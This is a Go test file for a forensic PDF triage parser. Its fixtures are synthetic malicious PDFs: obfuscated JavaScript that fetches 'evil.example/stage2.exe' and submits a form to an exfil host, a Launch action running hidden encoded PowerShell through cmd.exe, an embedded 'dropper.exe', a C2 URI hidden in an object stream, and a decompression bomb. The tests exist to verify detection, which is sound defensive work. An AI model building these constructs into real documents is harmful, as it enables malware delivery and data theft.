package pdftriage

import (
	"bytes"
	"compress/zlib"
	"crypto/sha256"
	"encoding/hex"
	"errors"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"tracefall/internal/model"
	"tracefall/internal/parsers"
)

func zlibCompress(t *testing.T, data []byte) []byte {
	t.Helper()
	var buf bytes.Buffer
	zw := zlib.NewWriter(&buf)
	if _, err := zw.Write(data); err != nil {
		t.Fatalf("zlib write: %v", err)
	}
	if err := zw.Close(); err != nil {
		t.Fatalf("zlib close: %v", err)
	}
	return buf.Bytes()
}

func sha256Hex(b []byte) string {
	sum := sha256.Sum256(b)
	return hex.EncodeToString(sum[:])
}

func writeTempPDF(t *testing.T, name string, content []byte) string {
	t.Helper()
	p := filepath.Join(t.TempDir(), name)
	if err := os.WriteFile(p, content, 0o600); err != nil {
		t.Fatalf("write temp pdf: %v", err)
	}
	return p
}

func TestParserMetadataAndDetection(t *testing.T) {
	p := New()
	if p.Name() != "pdftriage@1" {
		t.Fatalf("Name() = %q, want pdftriage@1", p.Name())
	}
	if p.ArtifactType() != model.ArtifactPDFDocument {
		t.Fatalf("ArtifactType() = %q, want %q", p.ArtifactType(), model.ArtifactPDFDocument)
	}

	detectCases := []struct {
		path string
		want bool
	}{
		{"Users/alice/Downloads/invoice.pdf", true},
		{"C:\\Users\\alice\\Desktop\\REPORT.PDF", true},
		{"report.Pdf", true},
		{"Users/alice/._invoice.pdf", false},
		{"Users/alice/invoice.pdf/", false},
		{"Users/alice/invoice.docx", false},
		{"", false},
	}
	for _, tc := range detectCases {
		if got := p.Detect(tc.path); got != tc.want {
			t.Errorf("Detect(%q) = %v, want %v", tc.path, got, tc.want)
		}
	}

	// Content detection & confirmation within first 1024 bytes.
	if !p.DetectContent([]byte("%PDF-1.7\n")) {
		t.Error("DetectContent rejected standard %PDF-1.7 header")
	}
	if !p.ConfirmContent([]byte("%PDF-2.0\r\n")) {
		t.Error("ConfirmContent rejected standard %PDF-2.0 header")
	}
	padded := append(bytes.Repeat([]byte(" "), 500), []byte("%PDF-1.4\n")...)
	if !p.DetectContent(padded) || !p.ConfirmContent(padded) {
		t.Error("expected %PDF- within first 1024 bytes to match")
	}
	tooFar := append(bytes.Repeat([]byte("A"), 1025), []byte("%PDF-1.7\n")...)
	if p.DetectContent(tooFar) || p.ConfirmContent(tooFar) {
		t.Error("expected %PDF- past 1024 bytes to be rejected")
	}
	if p.DetectContent([]byte("not a pdf")) || p.ConfirmContent([]byte("PK\x03\x04")) {
		t.Error("non-PDF header must not match")
	}
	if p.DetectContent(nil) || p.ConfirmContent([]byte("%PD")) {
		t.Error("short/empty header must not match")
	}
}

func TestBenignMinimalPDF(t *testing.T) {
	pdf := []byte(strings.Join([]string{
		"%PDF-1.7",
		"1 0 obj",
		"<< /Type /Catalog /Pages 2 0 R >>",
		"endobj",
		"2 0 obj",
		"<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
		"endobj",
		"3 0 obj",
		"<< /Type /Page /Parent 2 0 R /Resources << /Font << /F1 << /Type /Font /BaseFont /Arial#20MT >> >> >> >>",
		"endobj",
		"4 0 obj",
		"<< /Title (Quarterly Summary) /Author (Jane Analyst) /Creator (LibreOffice) /Producer (PDFWriter 1.0) /CreationDate (D:20260315102030Z) /ModDate (D:20260316123045+02'00') >>",
		"endobj",
		"5 0 obj",
		"<< /Type /Action /S /URI /URI (http://ns.adobe.com/xap/1.0/) >>",
		"endobj",
		"trailer",
		"<< /Root 1 0 R /Info 4 0 R >>",
		"%%EOF",
	}, "\n"))

	path := writeTempPDF(t, "benign.pdf", pdf)
	res, err := New().ParseWithContext(path, parsers.ParseContext{
		EvidencePath: "C/Users/jane/Documents/benign.pdf",
	})
	if err != nil {
		t.Fatalf("ParseWithContext error: %v", err)
	}
	if len(res.Events) != 1 || len(res.Raw) != 1 {
		t.Fatalf("got %d events / %d raw, want 1/1", len(res.Events), len(res.Raw))
	}

	ev := res.Events[0]
	if ev.EventType != model.EventPDFTriage {
		t.Errorf("EventType = %q, want %q", ev.EventType, model.EventPDFTriage)
	}
	if ev.ArtifactType != model.ArtifactPDFDocument {
		t.Errorf("ArtifactType = %q, want %q", ev.ArtifactType, model.ArtifactPDFDocument)
	}
	if ev.Parser != "pdftriage@1" {
		t.Errorf("Parser = %q, want pdftriage@1", ev.Parser)
	}
	if ev.FilePath != "C/Users/jane/Documents/benign.pdf" {
		t.Errorf("FilePath = %q, want evidence path", ev.FilePath)
	}
	if ev.User != "jane" {
		t.Errorf("User = %q, want jane", ev.User)
	}

	// ModDate 2026-03-16 12:30:45 +02:00 -> 2026-03-16 10:30:45 UTC
	wantTS := time.Date(2026, 3, 16, 10, 30, 45, 0, time.UTC)
	if !ev.Timestamp.Equal(wantTS) {
		t.Errorf("Timestamp = %v, want %v", ev.Timestamp, wantTS)
	}
	if res.Coverage.Undated != 0 {
		t.Errorf("Coverage.Undated = %d, want 0", res.Coverage.Undated)
	}

	checks := map[string]string{
		"record_kind":       "document_summary",
		"pdf_version":       "1.7",
		"file_sha256":       sha256Hex(pdf),
		"has_javascript":    "false",
		"has_open_action":   "false",
		"has_launch":        "false",
		"has_embedded_file": "false",
		"has_xfa":           "false",
		"has_richmedia":     "false",
		"has_submit_form":   "false",
		"embedded_count":    "0",
		"pdf_title":         "Quarterly Summary",
		"pdf_author":        "Jane Analyst",
		"pdf_creator":       "LibreOffice",
		"pdf_producer":      "PDFWriter 1.0",
	}
	for k, want := range checks {
		if got := ev.Extra[k]; got != want {
			t.Errorf("Extra[%q] = %q, want %q", k, got, want)
		}
	}
	// Benign schema URL should be excluded from uris, and /Arial#20MT space escape must not trigger obfuscated_names.
	if ev.Extra["uris"] != "" {
		t.Errorf("benign adobe schema URL leaked into Extra[uris]: %q", ev.Extra["uris"])
	}
	if ev.Extra["obfuscated_names"] != "" {
		t.Errorf("benign font space escape /Arial#20MT falsely flagged in obfuscated_names: %q", ev.Extra["obfuscated_names"])
	}
}

func TestMaliciousObfuscatedJSFlateStream(t *testing.T) {
	jsCode := []byte(`
		var s = unescape("%41%42%43");
		eval(s);
		app.launchURL("https://evil.example/stage2.exe", true);
		this.submitForm("https://exfil.example/gate.php");
		// schema noise: http://www.w3.org/1999/02/22-rdf-syntax-ns# http://purl.org/dc/elements/1.1/
	`)
	compressedJS := zlibCompress(t, jsCode)

	var buf bytes.Buffer
	buf.WriteString("%PDF-1.6\n")
	buf.WriteString("1 0 obj\n<< /Type /Catalog /Open#41ction 2 0 R >>\nendobj\n")
	buf.WriteString("2 0 obj\n<< /Type /Action /S /J#61vaScript /#4A#53 3 0 R >>\nendobj\n")
	fmt.Fprintf(&buf, "3 0 obj\n<< /Filter /Fl#61teDecode /Length %d >>\nstream\n", len(compressedJS))
	buf.Write(compressedJS)
	buf.WriteString("\nendstream\nendobj\n")
	buf.WriteString("trailer\n<< /Root 1 0 R >>\n%%EOF\n")

	path := writeTempPDF(t, "malicious_js.pdf", buf.Bytes())
	res, err := New().Parse(path)
	if err != nil {
		t.Fatalf("Parse error: %v", err)
	}
	if len(res.Events) != 1 {
		t.Fatalf("got %d events, want 1", len(res.Events))
	}

	ev := res.Events[0]
	if !ev.Timestamp.IsZero() || res.Coverage.Undated != 1 {
		t.Errorf("expected undated PDF event, got ts=%v undated=%d", ev.Timestamp, res.Coverage.Undated)
	}
	if ev.Extra["has_javascript"] != "true" {
		t.Errorf("has_javascript = %q, want true", ev.Extra["has_javascript"])
	}
	if ev.Extra["has_open_action"] != "true" {
		t.Errorf("has_open_action = %q, want true", ev.Extra["has_open_action"])
	}
	for _, wantAPI := range []string{"app.launchURL", "eval(", "unescape(", "this.submitForm"} {
		if !strings.Contains(ev.Extra["suspicious_js_apis"], wantAPI) {
			t.Errorf("suspicious_js_apis = %q, missing %q", ev.Extra["suspicious_js_apis"], wantAPI)
		}
	}
	if !strings.Contains(ev.Extra["js_preview"], "app.launchURL") {
		t.Errorf("js_preview = %q, expected JS snippet", ev.Extra["js_preview"])
	}
	if len(ev.Extra["js_preview"]) > maxJSPreviewBytes {
		t.Errorf("js_preview length %d exceeds cap %d", len(ev.Extra["js_preview"]), maxJSPreviewBytes)
	}
	for _, wantObf := range []string{"/J#61vaScript->/JavaScript", "/Open#41ction->/OpenAction", "/#4A#53->/JS", "/Fl#61teDecode->/FlateDecode"} {
		if !strings.Contains(ev.Extra["obfuscated_names"], wantObf) {
			t.Errorf("obfuscated_names = %q, missing %q", ev.Extra["obfuscated_names"], wantObf)
		}
	}
	if !strings.Contains(ev.Extra["uris"], "https://evil.example/stage2.exe") || !strings.Contains(ev.Extra["uris"], "https://exfil.example/gate.php") {
		t.Errorf("uris = %q, expected extracted malicious URLs", ev.Extra["uris"])
	}
	if strings.Contains(ev.Extra["uris"], "w3.org") || strings.Contains(ev.Extra["uris"], "purl.org") {
		t.Errorf("benign schema URLs must be filtered from uris: %q", ev.Extra["uris"])
	}
}

func TestLaunchActionCmdAndPowerShell(t *testing.T) {
	pdf := []byte(strings.Join([]string{
		"%PDF-1.5",
		"1 0 obj",
		"<< /Type /Catalog /OpenAction 2 0 R >>",
		"endobj",
		"2 0 obj",
		"<< /Type /Action /S /L#61unch /Win << /F (cmd.exe) /P (/c powershell.exe -NoP -W Hidden -Enc SQBFAFgA) >> >>",
		"endobj",
		"trailer << /Root 1 0 R >>",
		"%%EOF",
	}, "\n"))

	path := writeTempPDF(t, "launch.pdf", pdf)
	res, err := New().Parse(path)
	if err != nil {
		t.Fatalf("Parse error: %v", err)
	}
	if len(res.Events) != 1 {
		t.Fatalf("got %d events, want 1", len(res.Events))
	}
	ev := res.Events[0]
	if ev.Extra["has_launch"] != "true" {
		t.Errorf("has_launch = %q, want true", ev.Extra["has_launch"])
	}
	if ev.Extra["has_open_action"] != "true" {
		t.Errorf("has_open_action = %q, want true", ev.Extra["has_open_action"])
	}
	wantTarget := "cmd.exe /c powershell.exe -NoP -W Hidden -Enc SQBFAFgA"
	if ev.Extra["launch_target"] != wantTarget {
		t.Errorf("launch_target = %q, want %q", ev.Extra["launch_target"], wantTarget)
	}
	if ev.CommandLine != wantTarget {
		t.Errorf("CommandLine = %q, want %q", ev.CommandLine, wantTarget)
	}
	if !strings.Contains(ev.Extra["obfuscated_names"], "/L#61unch->/Launch") {
		t.Errorf("obfuscated_names = %q, missing /L#61unch->/Launch", ev.Extra["obfuscated_names"])
	}
}

func TestEmbeddedFilesPEAndZIP(t *testing.T) {
	// Synthetic PE payload with DOS MZ header + PE\x00\x00 signature at offset 0x40.
	pePayload := make([]byte, 128)
	pePayload[0], pePayload[1] = 'M', 'Z'
	pePayload[2], pePayload[3] = 0x90, 0x00
	pePayload[60] = 0x40 // e_lfanew = 64
	copy(pePayload[64:68], []byte{'P', 'E', 0x00, 0x00})
	copy(pePayload[72:], []byte("This program cannot be run in DOS mode"))

	// Synthetic ZIP payload.
	zipPayload := append([]byte{'P', 'K', 0x03, 0x04, 0x14, 0x00, 0x00, 0x00}, []byte("dummy-zip-body-12345")...)

	compPE := zlibCompress(t, pePayload)
	compZIP := zlibCompress(t, zipPayload)

	var buf bytes.Buffer
	buf.WriteString("%PDF-1.7\n")
	buf.WriteString("1 0 obj\n<< /Type /Catalog /Names << /EmbeddedFiles << /Names [ (dropper.exe) 2 0 R (docs.zip) 4 0 R ] >> >> >>\nendobj\n")
	buf.WriteString("2 0 obj\n<< /Type /Filespec /F (dropper.exe) /UF (dropper.exe) /EF << /F 3 0 R /UF 3 0 R >> >>\nendobj\n")
	fmt.Fprintf(&buf, "3 0 obj\n<< /Type /EmbeddedFile /Filter /FlateDecode /Length %d >>\nstream\n", len(compPE))
	buf.Write(compPE)
	buf.WriteString("\nendstream\nendobj\n")
	buf.WriteString("4 0 obj\n<< /Type /Filespec /F (C:\\\\Temp\\\\docs.zip) /UF (docs.zip) /EF << /F 5 0 R >> >>\nendobj\n")
	fmt.Fprintf(&buf, "5 0 obj\n<< /Type /EmbeddedFile /Filter [/FlateDecode] /Length %d >>\nstream\n", len(compZIP))
	buf.Write(compZIP)
	buf.WriteString("\nendstream\nendobj\n")
	buf.WriteString("trailer << /Root 1 0 R >>\n%%EOF\n")

	path := writeTempPDF(t, "embedded.pdf", buf.Bytes())
	res, err := New().Parse(path)
	if err != nil {
		t.Fatalf("Parse error: %v", err)
	}
	if len(res.Events) != 3 || len(res.Raw) != 3 {
		t.Fatalf("got %d events / %d raw, want 3/3 (1 summary + 2 embedded)", len(res.Events), len(res.Raw))
	}

	summary := res.Events[0]
	if summary.Extra["record_kind"] != "document_summary" {
		t.Fatalf("event[0] record_kind = %q, want document_summary", summary.Extra["record_kind"])
	}
	if summary.Extra["has_embedded_file"] != "true" {
		t.Errorf("has_embedded_file = %q, want true", summary.Extra["has_embedded_file"])
	}
	if summary.Extra["embedded_count"] != "2" {
		t.Errorf("embedded_count = %q, want 2", summary.Extra["embedded_count"])
	}

	// Verify both embedded files (deduped so /F and /UF pointing to obj 3 only emit once).
	byName := make(map[string]model.Event)
	for _, ev := range res.Events[1:] {
		if ev.Extra["record_kind"] != "embedded_file" {
			t.Errorf("embedded event record_kind = %q, want embedded_file", ev.Extra["record_kind"])
		}
		byName[ev.Extra["embedded_filename"]] = ev
	}

	peEv, ok := byName["dropper.exe"]
	if !ok {
		t.Fatalf("missing embedded_file event for dropper.exe; got keys %v", byName)
	}
	if peEv.Extra["embedded_magic"] != "PE/MZ" {
		t.Errorf("PE magic = %q, want PE/MZ", peEv.Extra["embedded_magic"])
	}
	if peEv.Extra["embedded_sha256"] != sha256Hex(pePayload) {
		t.Errorf("PE sha256 = %q, want %q", peEv.Extra["embedded_sha256"], sha256Hex(pePayload))
	}
	if peEv.Extra["embedded_size"] != fmt.Sprintf("%d", len(pePayload)) {
		t.Errorf("PE size = %q, want %d", peEv.Extra["embedded_size"], len(pePayload))
	}
	if peEv.Extra["embedded_ext"] != ".exe" {
		t.Errorf("PE ext = %q, want .exe", peEv.Extra["embedded_ext"])
	}

	zipEv, ok := byName["docs.zip"]
	if !ok {
		t.Fatalf("missing embedded_file event for docs.zip; got keys %v", byName)
	}
	if zipEv.Extra["embedded_magic"] != "ZIP/OOXML" {
		t.Errorf("ZIP magic = %q, want ZIP/OOXML", zipEv.Extra["embedded_magic"])
	}
	if zipEv.Extra["embedded_sha256"] != sha256Hex(zipPayload) {
		t.Errorf("ZIP sha256 = %q, want %q", zipEv.Extra["embedded_sha256"], sha256Hex(zipPayload))
	}
	if zipEv.Extra["embedded_size"] != fmt.Sprintf("%d", len(zipPayload)) {
		t.Errorf("ZIP size = %q, want %d", zipEv.Extra["embedded_size"], len(zipPayload))
	}
	if zipEv.Extra["embedded_ext"] != ".zip" {
		t.Errorf("ZIP ext = %q, want .zip", zipEv.Extra["embedded_ext"])
	}
}

func TestObjStmHiddenOpenActionAndURI(t *testing.T) {
	obj11 := `<< /Type /Action /S /URI /URI (https://c2.hidden-objstm.example/checkin) >>`
	obj12 := `<< /Type /Catalog /OpenAction 11 0 R /AA << /O << /S /JavaScript /JS (exportDataObject({cName:"payload.bin", nLaunch:2});) >> >> >>`
	header := fmt.Sprintf("11 0 12 %d ", len(obj11)+1)
	objStmPlain := []byte(header + obj11 + "\n" + obj12)
	compObjStm := zlibCompress(t, objStmPlain)

	var buf bytes.Buffer
	buf.WriteString("%PDF-1.7\n")
	fmt.Fprintf(&buf, "10 0 obj\n<< /Type /ObjStm /N 2 /First %d /Filter /FlateDecode /Length %d >>\nstream\n", len(header), len(compObjStm))
	buf.Write(compObjStm)
	buf.WriteString("\nendstream\nendobj\n")
	buf.WriteString("trailer << /Root 12 0 R >>\n%%EOF\n")

	path := writeTempPDF(t, "objstm_hidden.pdf", buf.Bytes())
	res, err := New().Parse(path)
	if err != nil {
		t.Fatalf("Parse error: %v", err)
	}
	if len(res.Events) != 1 {
		t.Fatalf("got %d events, want 1", len(res.Events))
	}
	ev := res.Events[0]

	if ev.Extra["has_objstm"] != "true" {
		t.Errorf("has_objstm = %q, want true", ev.Extra["has_objstm"])
	}
	if ev.Extra["has_open_action"] != "true" {
		t.Errorf("has_open_action = %q, want true", ev.Extra["has_open_action"])
	}
	if ev.Extra["has_uri"] != "true" {
		t.Errorf("has_uri = %q, want true", ev.Extra["has_uri"])
	}
	if ev.Extra["has_javascript"] != "true" {
		t.Errorf("has_javascript = %q, want true", ev.Extra["has_javascript"])
	}
	if !strings.Contains(ev.Extra["uris"], "https://c2.hidden-objstm.example/checkin") {
		t.Errorf("uris = %q, missing hidden ObjStm URI", ev.Extra["uris"])
	}
	if !strings.Contains(ev.Extra["suspicious_js_apis"], "exportDataObject") {
		t.Errorf("suspicious_js_apis = %q, missing exportDataObject", ev.Extra["suspicious_js_apis"])
	}
	for _, kw := range []string{"OpenAction", "URI", "JavaScript", "JS"} {
		if !strings.Contains(ev.Extra["objstm_hidden_keywords"], kw) {
			t.Errorf("objstm_hidden_keywords = %q, missing %q", ev.Extra["objstm_hidden_keywords"], kw)
		}
	}
}

func TestRiskyStructureFlags(t *testing.T) {
	pdf := []byte(strings.Join([]string{
		"%PDF-1.7",
		"1 0 obj",
		"<< /Type /Catalog /AcroForm << /XFA 2 0 R >> /AA << /WC << /S /SubmitForm /F (https://collector.example/submit) >> >> >>",
		"endobj",
		"2 0 obj",
		"<< /Subtype /RichMedia /Filter /JBIG2Decode /Next << /S /GoToR /F (remote.pdf) >> /Alt << /S /GoToE >> >>",
		"endobj",
		"trailer << /Root 1 0 R >>",
		"%%EOF",
	}, "\n"))

	path := writeTempPDF(t, "risky_flags.pdf", pdf)
	res, err := New().Parse(path)
	if err != nil {
		t.Fatalf("Parse error: %v", err)
	}
	ev := res.Events[0]
	for _, key := range []string{"has_xfa", "has_richmedia", "has_submit_form", "has_acroform", "has_jbig2", "has_gotor", "has_gotoe", "has_aa", "has_open_action"} {
		if ev.Extra[key] != "true" {
			t.Errorf("Extra[%q] = %q, want true", key, ev.Extra[key])
		}
	}
}

func TestFlateDecodeBombBoundedMemory(t *testing.T) {
	// 5 MiB of zeros compresses to ~5 KiB, exceeding the 2 MiB per-stream cap.
	bombPlain := make([]byte, 5<<20)
	bombComp := zlibCompress(t, bombPlain)

	var buf bytes.Buffer
	buf.WriteString("%PDF-1.7\n")
	buf.WriteString("1 0 obj\n<< /Type /Filespec /UF (bomb.bin) /EF << /F 2 0 R >> >>\nendobj\n")
	fmt.Fprintf(&buf, "2 0 obj\n<< /Type /EmbeddedFile /Filter /FlateDecode /Length %d >>\nstream\n", len(bombComp))
	buf.Write(bombComp)
	buf.WriteString("\nendstream\nendobj\n%%EOF\n")

	path := writeTempPDF(t, "flate_bomb.pdf", buf.Bytes())
	res, err := New().Parse(path)
	if err != nil {
		t.Fatalf("Parse error on flate bomb: %v", err)
	}
	if !res.Coverage.LimitReached {
		t.Errorf("expected Coverage.LimitReached = true on FlateDecode bomb")
	}
	if len(res.Events) != 2 {
		t.Fatalf("got %d events, want 2", len(res.Events))
	}
	if res.Events[0].Extra["decompress_limit_reached"] != "true" {
		t.Errorf("decompress_limit_reached = %q, want true", res.Events[0].Extra["decompress_limit_reached"])
	}
	ef := res.Events[1]
	if ef.Extra["embedded_size"] != fmt.Sprintf("%d", maxStreamDecompressBytes) {
		t.Errorf("embedded_size = %q, want capped %d", ef.Extra["embedded_size"], maxStreamDecompressBytes)
	}
	if ef.Extra["embedded_truncated"] != "true" {
		t.Errorf("embedded_truncated = %q, want true", ef.Extra["embedded_truncated"])
	}
}

func TestTotalDecompressionBudgetCap(t *testing.T) {
	// 5 streams each decompressing to 2 MiB -> 10 MiB total, must cap at 8 MiB total.
	chunk := zlibCompress(t, make([]byte, 2<<20))

	var buf bytes.Buffer
	buf.WriteString("%PDF-1.7\n")
	for i := 0; i < 5; i++ {
		fsNum := i*2 + 1
		stNum := i*2 + 2
		fmt.Fprintf(&buf, "%d 0 obj\n<< /Type /Filespec /UF (blob_%d.bin) /EF << /F %d 0 R >> >>\nendobj\n", fsNum, i, stNum)
		fmt.Fprintf(&buf, "%d 0 obj\n<< /Type /EmbeddedFile /Filter /FlateDecode /Length %d >>\nstream\n", stNum, len(chunk))
		buf.Write(chunk)
		buf.WriteString("\nendstream\nendobj\n")
	}
	buf.WriteString("%%EOF\n")

	path := writeTempPDF(t, "total_budget.pdf", buf.Bytes())
	res, err := New().Parse(path)
	if err != nil {
		t.Fatalf("Parse error: %v", err)
	}
	if !res.Coverage.LimitReached {
		t.Errorf("expected Coverage.LimitReached = true when exceeding 8 MiB total decompression cap")
	}
	if res.Events[0].Extra["decompress_limit_reached"] != "true" {
		t.Errorf("expected decompress_limit_reached = true")
	}
}

func TestTruncationMalformedAndNonPDFSafety(t *testing.T) {
	// 1. Oversized file graceful truncation via parseReader cap.
	oversized := append([]byte("%PDF-1.7\n1 0 obj\n<< /OpenAction << /S /JavaScript /JS (eval(1)) >> >>\nendobj\n"), bytes.Repeat([]byte("A"), 4096)...)
	res, err := parseReader(bytes.NewReader(oversized), int64(len(oversized)), 512, "oversized.pdf", "")
	if err != nil {
		t.Fatalf("oversized parseReader error: %v", err)
	}
	if len(res.Events) != 1 {
		t.Fatalf("got %d events, want 1", len(res.Events))
	}
	if res.Events[0].Extra["truncated"] != "true" {
		t.Errorf("Extra[truncated] = %q, want true", res.Events[0].Extra["truncated"])
	}
	if !res.Coverage.LimitReached || len(res.Coverage.Notes) == 0 {
		t.Errorf("expected LimitReached=true and truncation note, got %+v", res.Coverage)
	}
	if res.Events[0].Extra["has_javascript"] != "true" {
		t.Errorf("expected indicators in prefix before truncation cap to still be extracted")
	}

	// 2. Truncated mid-zlib / corrupt stream + deeply nested brackets (must not panic).
	malformed := []byte("%PDF-1.4\n1 0 obj\n" + strings.Repeat("<< /A ", 40) + strings.Repeat(" >>", 10) +
		"\nendobj\n2 0 obj\n<< /Type /ObjStm /N 999 /First 5 /Filter /FlateDecode /Length 999999 >>\nstream\n\x78\x9c\xff\xff\x00broken")
	malPath := writeTempPDF(t, "malformed.pdf", malformed)
	malRes, err := New().Parse(malPath)
	if err != nil {
		t.Fatalf("malformed PDF should triage cleanly without fatal error, got: %v", err)
	}
	if len(malRes.Events) != 1 {
		t.Fatalf("malformed PDF got %d events, want 1 summary event", len(malRes.Events))
	}

	// 3. Non-PDF file returns ErrInvalidPDF.
	nonPDFPath := writeTempPDF(t, "not_a_pdf.pdf", []byte("<html><body>not a pdf</body></html>"))
	_, err = New().Parse(nonPDFPath)
	if !errors.Is(err, ErrInvalidPDF) {
		t.Errorf("non-PDF Parse err = %v, want ErrInvalidPDF", err)
	}

	// 4. Empty file returns 0 events and nil error.
	emptyPath := writeTempPDF(t, "empty.pdf", nil)
	emptyRes, err := New().Parse(emptyPath)
	if err != nil {
		t.Errorf("empty file Parse err = %v, want nil", err)
	}
	if len(emptyRes.Events) != 0 {
		t.Errorf("empty file got %d events, want 0", len(emptyRes.Events))
	}
}

func TestClassifyEmbeddedMagicAllTypes(t *testing.T) {
	lnk := make([]byte, 32)
	copy(lnk[:4], []byte{0x4C, 0x00, 0x00, 0x00})
	copy(lnk[4:20], []byte{0x01, 0x14, 0x02, 0x00, 0x00, 0x00, 0x00, 0x00, 0xC0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x46})

	cases := []struct {
		name string
		data []byte
		ext  string
		want string
	}{
		{"PE", []byte{'M', 'Z', 0x90, 0x00, 0x03, 0x00}, ".exe", "PE/MZ"},
		{"ELF", []byte{0x7F, 'E', 'L', 'F', 0x02, 0x01}, ".elf", "ELF"},
		{"Mach-O", []byte{0xCF, 0xFA, 0xED, 0xFE, 0x07, 0x00}, "", "Mach-O"},
		{"ZIP", []byte{'P', 'K', 0x03, 0x04, 0x14, 0x00}, ".docx", "ZIP/OOXML"},
		{"OLE2", []byte{0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1}, ".doc", "OLE2"},
		{"PDF", []byte("%PDF-1.7\n"), ".pdf", "PDF"},
		{"LNK", lnk, ".lnk", "LNK"},
		{"ScriptPS1", []byte("powershell.exe -EncodedCommand AAAA"), ".ps1", "Script"},
		{"ScriptShebang", []byte("#!/bin/sh\ncurl http://evil.test\n"), "", "Script"},
		{"Unknown", []byte{0x01, 0x02, 0x03, 0x04, 0x05}, ".bin", "Unknown"},
	}
	for _, tc := range cases {
		if got := classifyEmbeddedMagic(tc.data, tc.ext); got != tc.want {
			t.Errorf("%s: classifyEmbeddedMagic = %q, want %q", tc.name, got, tc.want)
		}
	}
}
